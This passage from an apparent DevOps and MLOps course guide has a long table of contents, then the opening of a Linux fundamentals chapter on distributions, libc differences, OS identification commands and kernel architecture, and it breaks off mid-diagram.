- [Phase 08 (Part 2) — Shared Libraries, Security, Containers, Kubernetes & Hybrid CI/CD](#phase-08-part-2-shared-libraries-security-containers-kubernetes-hybrid-cicd)
  - [8.3 Shared Libraries & Safe Credentials Handling](#83-shared-libraries-safe-credentials-handling)
    - [A. Centralizing CI/CD Across Dozens of Microservices](#a-centralizing-cicd-across-dozens-of-microservices)
    - [B. Secret Interpolation Vulnerability (Groovy Double vs. Single Quotes)](#b-secret-interpolation-vulnerability-groovy-double-vs-single-quotes)
  - [8.4 Pipeline Security, RBAC & Disaster Recovery](#84-pipeline-security-rbac-disaster-recovery)
  - [8.5 Jenkins with Docker, Kubernetes & Hybrid GitHub Actions](#85-jenkins-with-docker-kubernetes-hybrid-github-actions)
  - [8.6 Trade-Off Analysis & Production Troubleshooting Playbook](#86-trade-off-analysis-production-troubleshooting-playbook)
- [Phase 08 (Part 3) — Industry Project 08: Enterprise Jenkins Pipeline](#phase-08-part-3-industry-project-08-enterprise-jenkins-pipeline)
  - [Business Scenario, Objectives & Architecture](#business-scenario-objectives-architecture)
  - [Complete Companion Source Excerpts](#complete-companion-source-excerpts)
    - [Thin Microservice Caller (`projects/phase-08-jenkins-enterprise/Jenkinsfile`)](#thin-microservice-caller-projectsphase-08-jenkins-enterprisejenkinsfile)
    - [Enterprise Shared Library (`projects/phase-08-jenkins-enterprise/vars/nexusSpringPipeline.groovy`)](#enterprise-shared-library-projectsphase-08-jenkins-enterprisevarsnexusspringpipelinegroovy)
  - [Validation, Security Controls & Failure Simulation](#validation-security-controls-failure-simulation)
- [Phase 08 (Part 4) — Practical Exercises and Interview Preparation](#phase-08-part-4-practical-exercises-and-interview-preparation)
  - [8.6 Practical Exercises (Section H)](#86-practical-exercises-section-h)
  - [8.7 Interview Preparation (Section I)](#87-interview-preparation-section-i)
- [Phase 08 Summary, Checkpoints, and Next Steps](#phase-08-summary-checkpoints-and-next-steps)
- [Phase 09 — Docker and Container Engineering](#phase-09-docker-and-container-engineering)
  - [9.1 Fundamentals: Containers vs. VMs & Linux Kernel Primitives](#91-fundamentals-containers-vs-vms-linux-kernel-primitives)
    - [Internal Docker Architecture](#internal-docker-architecture)
  - [9.2 Images, Copy-on-Write Layers, BuildKit & Multi-Stage Builds](#92-images-copy-on-write-layers-buildkit-multi-stage-builds)
  - [9.3 Volumes, Bind Mounts, Networking & Compose Spec](#93-volumes-bind-mounts-networking-compose-spec)
- [Phase 09 (Part 2) — Container Security, Scanning, Optimization & Troubleshooting](#phase-09-part-2-container-security-scanning-optimization-troubleshooting)
  - [9.4 Hardening & Supply-Chain Scanning (Topics 15–19)](#94-hardening-supply-chain-scanning-topics-1519)
  - [9.5 Trade-Off Analysis: Base Images & Build Tools](#95-trade-off-analysis-base-images-build-tools)
  - [9.6 Production Container Troubleshooting Playbook](#96-production-container-troubleshooting-playbook)
- [Phase 09 (Part 3) — Industry Project 09: Full-Stack Containerized NexusFlow](#phase-09-part-3-industry-project-09-full-stack-containerized-nexusflow)
  - [Architecture & Network Segmentation](#architecture-network-segmentation)
  - [Complete Companion Dockerfile (`projects/phase-09-docker-stack/Dockerfile.spring`)](#complete-companion-dockerfile-projectsphase-09-docker-stackdockerfilespring)
  - [Execution, Validation & Failure Simulation](#execution-validation-failure-simulation)
- [Phase 09 (Part 4) — Exercises and Interview Preparation](#phase-09-part-4-exercises-and-interview-preparation)
  - [9.6 Practical Exercises (Section H)](#96-practical-exercises-section-h)
  - [9.7 Interview Preparation (Section I)](#97-interview-preparation-section-i)
- [Phase 09 Summary, Checkpoints, and Next Steps](#phase-09-summary-checkpoints-and-next-steps)
- [Phase 10 — Terraform and Infrastructure as Code](#phase-10-terraform-and-infrastructure-as-code)
  - [10.1 Fundamentals: Declarative IaC, Terraform Graph & Execution Lifecycle](#101-fundamentals-declarative-iac-terraform-graph-execution-lifecycle)
  - [10.2 Core Language Building Blocks & Reusable Modules](#102-core-language-building-blocks-reusable-modules)
  - [10.3 State Files, Native S3 Locking & Multi-Environment Isolation](#103-state-files-native-s3-locking-multi-environment-isolation)
    - [Workspaces vs. Directory-Per-Environment](#workspaces-vs-directory-per-environment)
- [Phase 10 (Part 2) — Lifecycle, Imports, Testing, Security & IaC CI/CD](#phase-10-part-2-lifecycle-imports-testing-security-iac-cicd)
  - [10.4 Lifecycle Safety, Importing Existing Cloud Resources & Drift](#104-lifecycle-safety-importing-existing-cloud-resources-drift)
  - [10.5 Native Testing (`terraform test`), Security Scanning & CI/CD](#105-native-testing-terraform-test-security-scanning-cicd)
  - [10.6 Trade-Off Analysis & Production Troubleshooting](#106-trade-off-analysis-production-troubleshooting)
- [Phase 10 (Part 3) — Industry Project 10: Reusable AWS Terraform Suite](#phase-10-part-3-industry-project-10-reusable-aws-terraform-suite)
  - [Complete Production Root Module (`projects/phase-10-terraform-aws/envs/prod/main.tf`)](#complete-production-root-module-projectsphase-10-terraform-awsenvsprodmaintf)
  - [Validation & Live Execution Commands](#validation-live-execution-commands)
- [Phase 10 (Part 4) — Exercises and Interview Preparation](#phase-10-part-4-exercises-and-interview-preparation)
  - [10.4 Practical Exercises (Section H)](#104-practical-exercises-section-h)
  - [10.5 Interview Preparation (Section I)](#105-interview-preparation-section-i)
- [Phase 10 Summary, Checkpoints, and Next Steps](#phase-10-summary-checkpoints-and-next-steps)
- [Phase 11 — AWS Cloud Engineering](#phase-11-aws-cloud-engineering)
  - [11.1 AWS Global Infrastructure, Shared Responsibility & IAM Security](#111-aws-global-infrastructure-shared-responsibility-iam-security)
    - [A. Regions, Availability Zones & Fault Isolation](#a-regions-availability-zones-fault-isolation)
    - [B. IAM Policy Evaluation & High-Risk Gotchas](#b-iam-policy-evaluation-high-risk-gotchas)
  - [11.2 Compute (EC2/AMIs/Lambda) & Storage (EBS/S3/KMS)](#112-compute-ec2amislambda-storage-ebss3kms)
- [Phase 11 (Part 2) — VPC Networking, Load Balancers, RDS, Containers & FinOps](#phase-11-part-2-vpc-networking-load-balancers-rds-containers-finops)
  - [11.3 Multi-Tier VPC Topology, Security Groups vs. NACLs](#113-multi-tier-vpc-topology-security-groups-vs-nacls)
  - [11.4 Load Balancing, Auto Scaling, RDS & Compute Choices](#114-load-balancing-auto-scaling-rds-compute-choices)
  - [11.5 AWS FinOps Levers & Troubleshooting Playbook](#115-aws-finops-levers-troubleshooting-playbook)
- [Phase 11 (Part 3) — Industry Project 11: Highly Available AWS Full-Stack](#phase-11-part-3-industry-project-11-highly-available-aws-full-stack)
  - [Key Security & HA Configuration Excerpts (`terraform/ha_stack.tf`)](#key-security-ha-configuration-excerpts-terraformha_stacktf)
  - [Validation & Honest Scope Notice](#validation-honest-scope-notice)
- [Phase 11 (Part 4) — Exercises and Interview Preparation](#phase-11-part-4-exercises-and-interview-preparation)
  - [11.6 Practical Exercises (Section H)](#116-practical-exercises-section-h)
  - [11.7 Interview Preparation (Section I)](#117-interview-preparation-section-i)
- [Phase 11 Summary, Checkpoints, and Next Steps](#phase-11-summary-checkpoints-and-next-steps)
- [Phase 12 — Kubernetes and Advanced Container Orchestration](#phase-12-kubernetes-and-advanced-container-orchestration)
  - [12.1 Control Plane, Worker Nodes & Request Lifecycle](#121-control-plane-worker-nodes-request-lifecycle)
  - [12.2 Workloads, Storage, Config, Health Probes & Gateway API](#122-workloads-storage-config-health-probes-gateway-api)
    - [Health Probe Separation (Prevents Cascading Restarts!)](#health-probe-separation-prevents-cascading-restarts)
- [Phase 12 (Part 2) — Scaling, Helm 4, Security, EKS & Troubleshooting](#phase-12-part-2-scaling-helm-4-security-eks-troubleshooting)
  - [12.3 Autoscaling, Scheduling & Disruption Protection](#123-autoscaling-scheduling-disruption-protection)
  - [12.4 Helm 4, RBAC, NetworkPolicies & Amazon EKS 1.37](#124-helm-4-rbac-networkpolicies-amazon-eks-137)
  - [12.5 Kubernetes Production Troubleshooting Playbook](#125-kubernetes-production-troubleshooting-playbook)
- [Phase 12 (Part 3) — Industry Project 12: Production Spring Boot on Amazon EKS](#phase-12-part-3-industry-project-12-production-spring-boot-on-amazon-eks)
  - [Key Helm Values (`charts/order-service/values.yaml`)](#key-helm-values-chartsorder-servicevaluesyaml)
  - [Validation & Cluster Deployment Commands](#validation-cluster-deployment-commands)
- [Phase 12 (Part 4) — Exercises and Interview Preparation](#phase-12-part-4-exercises-and-interview-preparation)
  - [12.6 Practical Exercises (Section H)](#126-practical-exercises-section-h)
  - [12.7 Interview Preparation (Section I)](#127-interview-preparation-section-i)
- [Phase 12 Summary, Checkpoints, and Next Steps](#phase-12-summary-checkpoints-and-next-steps)
- [Phase 13 — GitOps and Modern Deployment Engineering](#phase-13-gitops-and-modern-deployment-engineering)
  - [13.1 OpenGitOps Principles & Argo CD Internal Architecture](#131-opengitops-principles-argo-cd-internal-architecture)
    - [The 4 OpenGitOps Principles](#the-4-opengitops-principles)
  - [13.2 Repository Structure, Helm vs. Kustomize & Multi-Env Promotion](#132-repository-structure-helm-vs-kustomize-multi-env-promotion)
  - [13.3 Sync Lifecycle, Drift, Rollbacks, Security & Progressive Delivery](#133-sync-lifecycle-drift-rollbacks-security-progressive-delivery)
  - [13.4 Trade-Off Analysis & Troubleshooting Playbook](#134-trade-off-analysis-troubleshooting-playbook)
- [Phase 13 (Part 2) — Industry Project 13: GitHub + Argo CD + Rollouts](#phase-13-part-2-industry-project-13-github-argo-cd-rollouts)
  - [Companion Manifests (`argocd/applicationset-envs.yaml` & `rollouts/order-service-rollout.yaml`)](#companion-manifests-argocdapplicationset-envsyaml-rolloutsorder-service-rolloutyaml)
  - [Execution & Offline Validation](#execution-offline-validation)
- [Phase 13 (Part 3) — Exercises and Interview Preparation](#phase-13-part-3-exercises-and-interview-preparation)
  - [13.3 Exercises (Section H)](#133-exercises-section-h)
  - [13.4 Interview Preparation (Section I)](#134-interview-preparation-section-i)
- [Phase 13 Summary, Checkpoints, and Next Steps](#phase-13-summary-checkpoints-and-next-steps)
- [Phase 14 — Monitoring, Logging and Observability](#phase-14-monitoring-logging-and-observability)
  - [14.1 Monitoring vs. Observability & The Three Telemetry Pillars](#141-monitoring-vs-observability-the-three-telemetry-pillars)
  - [14.2 PromQL, Golden Signals, JVM/Infra Metrics & ELK vs. Loki](#142-promql-golden-signals-jvminfra-metrics-elk-vs-loki)
  - [14.3 SLIs, SLOs, SLAs & Multi-Window Burn-Rate Alerting](#143-slis-slos-slas-multi-window-burn-rate-alerting)
  - [14.4 Observability Pitfalls & Troubleshooting Playbook](#144-observability-pitfalls-troubleshooting-playbook)
- [Phase 14 (Part 2) — Industry Project 14: Unified Observability Stack](#phase-14-part-2-industry-project-14-unified-observability-stack)
  - [Unified OTel Pipeline (`projects/phase-14-observability/otel/otel-collector-config.yaml`)](#unified-otel-pipeline-projectsphase-14-observabilityotelotel-collector-configyaml)
  - [Validation & Local Stack Launch](#validation-local-stack-launch)
- [Phase 14 (Part 3) — Exercises and Interview Preparation](#phase-14-part-3-exercises-and-interview-preparation)
  - [14.4 Exercises (Section H)](#144-exercises-section-h)
  - [14.5 Interview Preparation (Section I)](#145-interview-preparation-section-i)
- [Phase 14 Summary, Checkpoints, and Next Steps](#phase-14-summary-checkpoints-and-next-steps)
- [Phase 15 — DevSecOps and Software Supply Chain Security](#phase-15-devsecops-and-software-supply-chain-security)
  - [15.1 Secure SDLC & Shift-Left Security Architecture](#151-secure-sdlc-shift-left-security-architecture)
    - [Complete Security Testing Taxonomy](#complete-security-testing-taxonomy)
  - [15.2 Software Supply-Chain Security: SBOM, Cosign & Kyverno CEL](#152-software-supply-chain-security-sbom-cosign-kyverno-cel)
  - [15.3 Secrets Management: Vault `v2.2.3`, OpenBao `v2.7.4` & ESO](#153-secrets-management-vault-v223-openbao-v274-eso)
  - [15.4 DevSecOps Troubleshooting & Incident Playbook](#154-devsecops-troubleshooting-incident-playbook)
- [Phase 15 (Part 2) — Project 15, Exercises & Interview Prep](#phase-15-part-2-project-15-exercises-interview-prep)
  - [15.5 Industry Project 15: End-to-End DevSecOps Gate (`projects/phase-15-devsecops/`)](#155-industry-project-15-end-to-end-devsecops-gate-projectsphase-15-devsecops)
    - [Kyverno `v1.20.0` CEL Policy (`policies/require-nonroot-and-no-latest.yaml`)](#kyverno-v1200-cel-policy-policiesrequire-nonroot-and-no-latestyaml)
    - [External Secrets Operator (`external-secrets/order-service-secret.yaml`)](#external-secrets-operator-external-secretsorder-service-secretyaml)
    - [Run Offline Validation](#run-offline-validation)
  - [15.6 Exercises (Section H)](#156-exercises-section-h)
  - [15.7 Interview Preparation (Section I)](#157-interview-preparation-section-i)
- [Phase 15 Summary, Checkpoints, and Next Steps](#phase-15-summary-checkpoints-and-next-steps)
- [Phase 16 — MLOps Fundamentals and Machine Learning Infrastructure](#phase-16-mlops-fundamentals-and-machine-learning-infrastructure)
  - [16.1 Why Classical DevOps Isn't Enough for ML Systems](#161-why-classical-devops-isnt-enough-for-ml-systems)
  - [16.2 Core MLOps Stack: DVC, MLflow, Airflow & Kubeflow](#162-core-mlops-stack-dvc-mlflow-airflow-kubeflow)
    - [Airflow `v3.4.1` vs. Kubeflow Pipelines](#airflow-v341-vs-kubeflow-pipelines)
  - [16.3 Production MLOps Troubleshooting & Failure Modes](#163-production-mlops-troubleshooting-failure-modes)
- [Phase 16 (Part 2) — Project 16, Exercises & Interview Prep](#phase-16-part-2-project-16-exercises-interview-prep)
  - [16.3 Industry Project 16: Reproducible Churn Training Pipeline (`projects/phase-16-mlops-training/`)](#163-industry-project-16-reproducible-churn-training-pipeline-projectsphase-16-mlops-training)
    - [Key Pipeline Guarantees (`src/train_pipeline.py`)](#key-pipeline-guarantees-srctrain_pipelinepy)
    - [Run & Verify Locally](#run-verify-locally)
  - [16.4 Exercises (Section H)](#164-exercises-section-h)
  - [16.5 Interview Preparation (Section I)](#165-interview-preparation-section-i)
- [Phase 16 Summary, Checkpoints, and Next Steps](#phase-16-summary-checkpoints-and-next-steps)
- [Phase 17 — ML Model Serving, Inference and Monitoring](#phase-17-ml-model-serving-inference-and-monitoring)
  - [17.1 Model Serialization & Serving Architecture](#171-model-serialization-serving-architecture)
  - [17.2 Real-Time vs. Batch vs. GPU Serving & Framework Selection](#172-real-time-vs-batch-vs-gpu-serving-framework-selection)
  - [17.3 Monitoring, Data Drift vs. Concept Drift & Automated Retraining](#173-monitoring-data-drift-vs-concept-drift-automated-retraining)
  - [17.4 ML Serving Troubleshooting Playbook](#174-ml-serving-troubleshooting-playbook)
- [Phase 17 (Part 2) — Project 17, Exercises & Interview Prep](#phase-17-part-2-project-17-exercises-interview-prep)
  - [17.5 Industry Project 17: Live ML Inference & PSI Drift API (`projects/phase-17-ml-serving/`)](#175-industry-project-17-live-ml-inference-psi-drift-api-projectsphase-17-ml-serving)
    - [Core Drift Math (`src/serving.py`)](#core-drift-math-srcservingpy)
    - [Run & Verify Locally](#run-verify-locally-1)
  - [17.6 Exercises (Section H)](#176-exercises-section-h)
  - [17.7 Interview Preparation (Section I)](#177-interview-preparation-section-i)
- [Phase 17 Summary, Checkpoints, and Next Steps](#phase-17-summary-checkpoints-and-next-steps)
- [Phase 18 — LLMOps and Generative AI Infrastructure](#phase-18-llmops-and-generative-ai-infrastructure)
  - [18.1 LLM Inference Internals: Prefill, Decode, KV Cache & PagedAttention](#181-llm-inference-internals-prefill-decode-kv-cache-pagedattention)
  - [18.2 GPU VRAM Sizing, Quantization & Hosted vs. Self-Hosted](#182-gpu-vram-sizing-quantization-hosted-vs-self-hosted)
    - [Hosted API vs. Self-Hosted `vLLM` vs. Local Ollama](#hosted-api-vs-self-hosted-vllm-vs-local-ollama)
  - [18.3 API Gateway Controls: TPM Rate Limits, Routing & FinOps](#183-api-gateway-controls-tpm-rate-limits-routing-finops)
  - [18.4 LLMOps Troubleshooting Playbook](#184-llmops-troubleshooting-playbook)
- [Phase 18 (Part 2) — Project 18, Exercises & Interview Prep](#phase-18-part-2-project-18-exercises-interview-prep)
  - [18.5 Industry Project 18: Scalable Multi-Model LLM Gateway (`projects/phase-18-llmops-gateway/`)](#185-industry-project-18-scalable-multi-model-llm-gateway-projectsphase-18-llmops-gateway)
    - [Kubernetes `vLLM v0.35.0` GPU Manifest (`k8s/vllm-deployment.yaml`)](#kubernetes-vllm-v0350-gpu-manifest-k8svllm-deploymentyaml)
    - [Run & Verify Locally](#run-verify-locally-2)
  - [18.6 Exercises (Section H)](#186-exercises-section-h)
  - [18.7 Interview Preparation (Section I)](#187-interview-preparation-section-i)
- [Phase 18 Summary, Checkpoints, and Next Steps](#phase-18-summary-checkpoints-and-next-steps)
- [Phase 19 — RAG Systems, AI Agents and AgentOps](#phase-19-rag-systems-ai-agents-and-agentops)
  - [19.1 Production RAG Engineering Architecture (Topics 1–13)](#191-production-rag-engineering-architecture-topics-113)
    - [Key Production RAG Decisions](#key-production-rag-decisions)
  - [19.2 AI Agent Engineering & Production AgentOps (Topics 14–30)](#192-ai-agent-engineering-production-agentops-topics-1430)
  - [19.3 RAG & AgentOps Troubleshooting Playbook](#193-rag-agentops-troubleshooting-playbook)
- [Phase 19 (Part 2) — Project 19, Exercises & Interview Prep](#phase-19-part-2-project-19-exercises-interview-prep)
  - [19.4 Industry Project 19: Guarded Multi-Agent Hybrid RAG (`projects/phase-19-rag-agents/`)](#194-industry-project-19-guarded-multi-agent-hybrid-rag-projectsphase-19-rag-agents)
    - [Core Security & Retrieval Logic (`src/rag_agent_platform.py`)](#core-security-retrieval-logic-srcrag_agent_platformpy)
    - [Run & Verify Locally](#run-verify-locally-3)
  - [19.5 Exercises (Section H)](#195-exercises-section-h)
  - [19.6 Interview Preparation (Section I)](#196-interview-preparation-section-i)
- [Phase 19 Summary, Checkpoints, and Next Steps](#phase-19-summary-checkpoints-and-next-steps)
- [Phase 20 — Enterprise Production Engineering and Final Capstone](#phase-20-enterprise-production-engineering-and-final-capstone)
  - [20.1 Unifying All 7 Layers: The NexusFlow Enterprise AI Platform](#201-unifying-all-7-layers-the-nexusflow-enterprise-ai-platform)
    - [Component Responsibilities & Communication Contracts](#component-responsibilities-communication-contracts)
  - [20.2 End-to-End Request, RAG, ML, and Agent Sequence Flow](#202-end-to-end-request-rag-ml-and-agent-sequence-flow)
  - [20.3 Zero-Trust Software & AI Supply-Chain Delivery Loop](#203-zero-trust-software-ai-supply-chain-delivery-loop)
  - [20.4 Multi-AZ High Availability & Cross-Region DR Topology](#204-multi-az-high-availability-cross-region-dr-topology)
  - [20.5 Master Traceability Matrix Across All 20 Phases](#205-master-traceability-matrix-across-all-20-phases)
- [Phase 20 (Part 2) — HA, Autoscaling, DR, Incident Ops, SLOs & FinOps](#phase-20-part-2-ha-autoscaling-dr-incident-ops-slos-finops)
  - [20.6 Reliability Engineering & Autoscaling Strategy](#206-reliability-engineering-autoscaling-strategy)
  - [20.7 Disaster Recovery (DR), Backups & Game Days](#207-disaster-recovery-dr-backups-game-days)
  - [20.8 SLO Implementation & Multi-Window Burn-Rate Alerting](#208-slo-implementation-multi-window-burn-rate-alerting)
  - [20.9 Incident Management (SEV-1 to SEV-4) & Postmortems](#209-incident-management-sev-1-to-sev-4-postmortems)
  - [20.10 Enterprise FinOps & AI Cost Optimization](#2010-enterprise-finops-ai-cost-optimization)
    - [Reference Monthly Baseline Budget (Illustrative Mid-Scale Production)](#reference-monthly-baseline-budget-illustrative-mid-scale-production)
- [Phase 20 (Part 3) — Capstone Project 20, Exercises & Principal Interviews](#phase-20-part-3-capstone-project-20-exercises-principal-interviews)
  - [20.11 Project 20: NexusFlow Enterprise AI Platform Capstone](#2011-project-20-nexusflow-enterprise-ai-platform-capstone)
    - [1–5. Business Scenario, Problem, Objectives, Functional & Non-Functional Requirements](#15-business-scenario-problem-objectives-functional-non-functional-requirements)
    - [6–10. Technology Selection, Architecture & Complete Folder Structure](#610-technology-selection-architecture-complete-folder-structure)
    - [11–16. Installation, Execution, Testing & Validation](#1116-installation-execution-testing-validation)
    - [17–22. Failure Simulation, Troubleshooting, Security, Performance & Cost Notes](#1722-failure-simulation-troubleshooting-security-performance-cost-notes)
    - [23. Final Deliverables Checklist](#23-final-deliverables-checklist)
  - [20.12 Capstone Hands-On Exercises](#2012-capstone-hands-on-exercises)
  - [20.13 Principal-Level System Design & Interview Q&A](#2013-principal-level-system-design-interview-qa)
- [Phase 20 (Part 4) — Final Summary, Mastery Checklist & Release Sign-Off](#phase-20-part-4-final-summary-mastery-checklist-release-sign-off)
  - [Final 20-Phase Completion Summary](#final-20-phase-completion-summary)
  - [Role-Based Mastery Takeaways](#role-based-mastery-takeaways)
  - [Production Go-Live Readiness Gate (20-Point Sign-Off)](#production-go-live-readiness-gate-20-point-sign-off)
  - [Honest Scope & Local Verification Disclaimer](#honest-scope-local-verification-disclaimer)
- [Appendix A — Glossary of Terms](#appendix-a-glossary-of-terms)
- [Appendix B — Official Documentation and References](#appendix-b-official-documentation-and-references)
  - [Phase 01 — Linux Administration & OS Fundamentals](#phase-01-linux-administration-os-fundamentals)
  - [Phase 02 — Computer Networking & Reverse Proxies](#phase-02-computer-networking-reverse-proxies)
  - [Phase 03 — Git, GitHub & Professional Workflows](#phase-03-git-github-professional-workflows)
  - [Phase 04 — Bash, Python & Infrastructure Automation](#phase-04-bash-python-infrastructure-automation)
  - [Phase 05 — Ansible & Configuration Management](#phase-05-ansible-configuration-management)
  - [Phase 06 — Build Automation & Application Testing](#phase-06-build-automation-application-testing)
  - [Phase 07 — GitHub Actions CI/CD Engineering](#phase-07-github-actions-cicd-engineering)
  - [Phase 08 — Jenkins Enterprise CI/CD](#phase-08-jenkins-enterprise-cicd)
  - [Phase 09 — Docker & Container Engineering](#phase-09-docker-container-engineering)
  - [Phase 10 — Terraform & Infrastructure as Code](#phase-10-terraform-infrastructure-as-code)
  - [Phase 11 — AWS Cloud Engineering](#phase-11-aws-cloud-engineering-1)
  - [Phase 12 — Kubernetes & Amazon EKS](#phase-12-kubernetes-amazon-eks)
  - [Phase 13 — GitOps & Argo CD](#phase-13-gitops-argo-cd)
  - [Phase 14 — Observability & SRE](#phase-14-observability-sre)
  - [Phase 15 — DevSecOps & Supply Chain Security](#phase-15-devsecops-supply-chain-security)
  - [Phase 16 — MLOps Training & Infrastructure](#phase-16-mlops-training-infrastructure)
  - [Phase 17 — ML Model Serving & Drift Monitoring](#phase-17-ml-model-serving-drift-monitoring)
  - [Phase 18 — LLMOps & Generative AI Infrastructure](#phase-18-llmops-generative-ai-infrastructure)
  - [Phase 19 — RAG Systems, AI Agents & AgentOps](#phase-19-rag-systems-ai-agents-agentops)
  - [Phase 20 — Enterprise Production Engineering & Final Capstone](#phase-20-enterprise-production-engineering-final-capstone)


---

<!-- SOURCE: chapters/phase_01_linux/01_part1_architecture_os_fs.md -->

# Phase 01 — Linux Administration and Operating System Fundamentals

> **Verified Phase 01 Baseline (December 2026):**  
> **Primary Lab OS:** Ubuntu 26.04 LTS (*Resolute Raccoon* — Kernel 7.0 GA, `systemd` v259, OpenSSH 10.2p1, GNU Bash 5.3.9, Chrony 4.8)  
> **Enterprise Cross-Checks:** Ubuntu 24.04 LTS (*Noble Numbat* — Kernel 6.8, `systemd` v255.4, OpenSSH 9.6p1, Bash 5.2.21), Debian 13.8 (*Trixie* — Kernel 6.12 LTS, `systemd` 257, OpenSSH 10.0p1), RHEL 10.3 (Kernel 6.12.0 series, OpenSSH 9.9, Image Mode `bootc`), Alpine Linux 3.25.1 (`musl`, BusyBox, OpenRC)  
> **Phase Project:** `projects/phase-01-linux-admin-toolkit/` — *NexusOps Linux Server Administration & Automation Toolkit*

---

## 1.1 Introduction to Linux and Distributions (Topics 1–2)

### A. Fundamentals

**What is Linux?**  
Strictly speaking, **Linux** is a monolithic, Unix-like operating system **kernel** first released by Linus Torvalds in 1991. What engineers call "a Linux server" is a **Linux distribution** combining the Linux kernel with a C standard library (`glibc` or `musl`), user-space utilities (GNU Coreutils or BusyBox), an init/service manager (`systemd` or OpenRC), a package manager (`apt`, `dnf`, or `apk`), and security frameworks (AppArmor or SELinux).

**Why is it needed and what problem does it solve?**  
Modern backend, cloud, and AI infrastructure requires an operating system that is:
- **Automatable and headless-first:** text configuration files, deterministic CLI interfaces, and scriptable APIs (`systemd`, `/proc`, `/sys`).
- **Predictably licensed and open-source:** inspectable source code, zero per-core OS license tax at hyperscale, and fast CVE patching across CPU architectures (`x86_64`, `arm64`/Graviton, RISC-V).
- **Container- and GPU-native:** Linux primitives (**namespaces**, **cgroups v2**, **OverlayFS**, **eBPF**) *are* the runtime foundation of Docker, Kubernetes, and modern NVIDIA CUDA/ROCm AI compute nodes.

**When to use vs. when not to use Linux:**
- **Use Linux** for web/API servers (Spring Boot, FastAPI, Node.js, Go), databases, message brokers, Kubernetes nodes, CI/CD runners, and ML/LLM training and inference servers.
- **Avoid raw Linux VM administration** when a managed platform eliminates undifferentiated heavy lifting (for example, AWS RDS instead of self-managed PostgreSQL patches on a small team), or when workloads specifically require Windows kernel APIs (.NET Framework legacy apps, Active Directory Domain Controllers, Windows desktop automation).

### B. Distribution Families Compared

Understanding **lineage** prevents wasted debugging hours—commands, paths, and security modules differ sharply across families:

| Family / Distro | Verified Release | C Library / Init | Package Mgr | Default LSM | Typical Production Role |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **Ubuntu LTS** (Debian lineage) | **26.04 LTS** / **24.04 LTS** | `glibc` / `systemd` (259 / 255.4) | `apt` / `dpkg` | AppArmor | Cloud VMs, EKS/GKE worker nodes, GPU/CUDA AI hosts, developer workstations |
| **Debian** (Upstream) | **13.8** (*Trixie*) | `glibc` / `systemd` (257) | `apt` / `dpkg` | AppArmor | Minimal stable servers, upstream base for slim Docker images |
| **RHEL / Rocky / Alma** (RPM lineage) | **RHEL 10.3** / **9.9** | `glibc` / `systemd` | `dnf` / `rpm` | SELinux (Enforcing) | Banks, government, regulated enterprises, FIPS compliance, Image Mode (`bootc`) |
| **Amazon Linux 2023** (RPM lineage) | AL2023 | `glibc` / `systemd` | `dnf` / `rpm` | SELinux (Permissive/custom) | AWS-tuned EC2/ECS/EKS compute nodes with deterministic package-repo locking |
| **Alpine Linux** (Independent) | **3.25.1** | `musl` / OpenRC | `apk` | Minimal (seccomp/grsec optional) | Ultra-small container images (~5–8 MB), sidecars, edge proxies |

> **Legacy vs. Modern Shift — `glibc` vs. `musl` Pitfall for Java & AI Engineers:**  
> Alpine uses `musl libc` instead of GNU `glibc`. Many Python ML wheels (`torch`, `numpy`, `scipy`, CUDA bindings) ship `manylinux` binaries compiled against `glibc`; installing them on Alpine triggers slow source compilation or silent runtime crashes. DNS resolution edge cases also differ under `musl`. Use **Debian-slim** or **Ubuntu/Distroless** for Python/AI and JVM workloads unless you explicitly validate `musl` builds.

> **Modern Shift — RHEL 10 Image Mode (`bootc`):**  
> Traditional servers mutate in place via `apt`/`dnf`. RHEL 10 introduced container-native **Image Mode** (`bootc`), letting teams build, scan, sign, and roll back the entire OS image through container registries and GitOps workflows—bridging Linux administration (Phase 01) directly with immutable container platforms (Phases 09, 13, and 15).

### C. Checking OS & Kernel Identity

```bash
# Always inspect the exact OS release, kernel, architecture, and init system first
cat /etc/os-release
uname -srmo
ps -p 1 -o comm=
dpkg --print-architecture 2>/dev/null || rpm --eval '%{_arch}' 2>/dev/null || uname -m
```

- `/etc/os-release` is the standardized, distro-agnostic source of truth (prefer it over legacy `lsb_release` or `/etc/redhat-release`).
- `ps -p 1 -o comm=` confirms whether PID 1 is `systemd` (or `init`/OpenRC/container entrypoint like `java`/`tini`).

---

## 1.2 Linux Architecture: Kernel Space, User Space, and System Calls (Topics 3–4)

### A. Fundamentals

CPU architectures enforce **hardware privilege rings** (`Ring 0` supervisor/kernel mode vs. `Ring 3` unprivileged user mode on `x86_64`, or `EL1`/`EL0` on `arm64`). This isolation stops a buggy Spring Boot service or crashing Python script from corrupting another process's memory or writing raw blocks to disk.

- **User space (`Ring 3`):** Shells, JVM, Python interpreter, Nginx, `systemd` daemons, `glibc`. Cannot directly touch hardware or kernel memory.
- **System Call Interface (SCI):** Controlled gate (e.g., `syscall` instruction on `x86_64`) enabling user space to request kernel services (`openat`, `read`, `write`, `clone`, `mmap`, `futex`, `socket`, `epoll_wait`).
- **Kernel space (`Ring 0`):** Process scheduler (**EEVDF** / `sched_ext`), virtual memory manager, Virtual File System (**VFS**), network stack (TCP/IP, Netfilter/`nftables`), device drivers (NVMe, NIC, GPU), **cgroups v2**, **namespaces**, and **LSM** hooks (AppArmor/SELinux).

### B. Architecture Diagram

```mermaid
flowchart TB
    subgraph US["User Space (Ring 3 / EL0 — Unprivileged)"]
        APP["Applications: Java 25 JVM / Python FastAPI / Nginx / Bash"]
        LIB["Standard Libraries: glibc or musl / OpenSSL / CUDA Runtime"]
        SYS["System Daemons: systemd (PID 1) / sshd / journald / chronyd"]
        APP --> LIB
        SYS --> LIB
    end

    SCI["System Call Interface (SCI) — syscall / sysenter trap + LSM Security Checks"]
    LIB --> SCI
    APP -. "Direct syscall (rare, e.g. Go runtime)" .-> SCI

    subgraph KS["Kernel Space (Ring 0 / EL1 — Privileged)"]
        SCHED["CPU Scheduler (EEVDF + sched_ext BPF)"]
        MM["Memory Mgmt (Virtual Memory / Page Cache / OOM)"]
        VFS["VFS Layer (ext4 / XFS / OverlayFS / procfs / sysfs)"]
        NET["Network Stack (Sockets / TCP-IP / nftables / eBPF)"]
        ISO["Container Primitives (Namespaces / cgroups v2)"]
        DRV["Device Drivers (NVMe / VirtIO / NIC / GPU)"]
        VFS --> DRV
        NET --> DRV
    end

    SCI --> SCHED
    SCI --> MM
    SCI --> VFS
    SCI --> NET
    SCI --> ISO

    subgraph HW["Hardware / Hypervisor"]
        CPU["CPU / Cores / NUMA"]
        RAM["DRAM / HBM"]
